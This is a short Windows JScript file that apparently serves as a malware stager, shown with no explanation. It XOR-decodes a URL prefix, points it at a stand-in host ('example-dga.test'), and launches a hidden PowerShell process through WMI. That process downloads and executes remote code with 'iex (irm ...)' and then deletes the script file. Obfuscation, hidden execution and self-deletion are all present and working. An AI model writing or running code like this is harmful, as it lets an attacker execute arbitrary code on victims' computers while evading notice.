var k = 95;
var a = "powershell";
var cmd = a + " -nop -w hidden -c \"$k=" + k + ";$d=@(55,43,43,47,44,101,112,112);$u=-join($d|%{[char]($_ -bxor $k)});$u+='example-dga.test/1.php?s=AAAA';iex (irm $u);Remove-Item -Force '" + WScript.ScriptFullName + "'\"";
var svc = GetObject("winmgmts:root\\cimv2");
var su = svc.Get("Win32_ProcessStartup").SpawnInstance_();
su.ShowWindow = 0;
var p = svc.Get("Win32_Process");
var pid;
p.Create(cmd, null, su, pid);
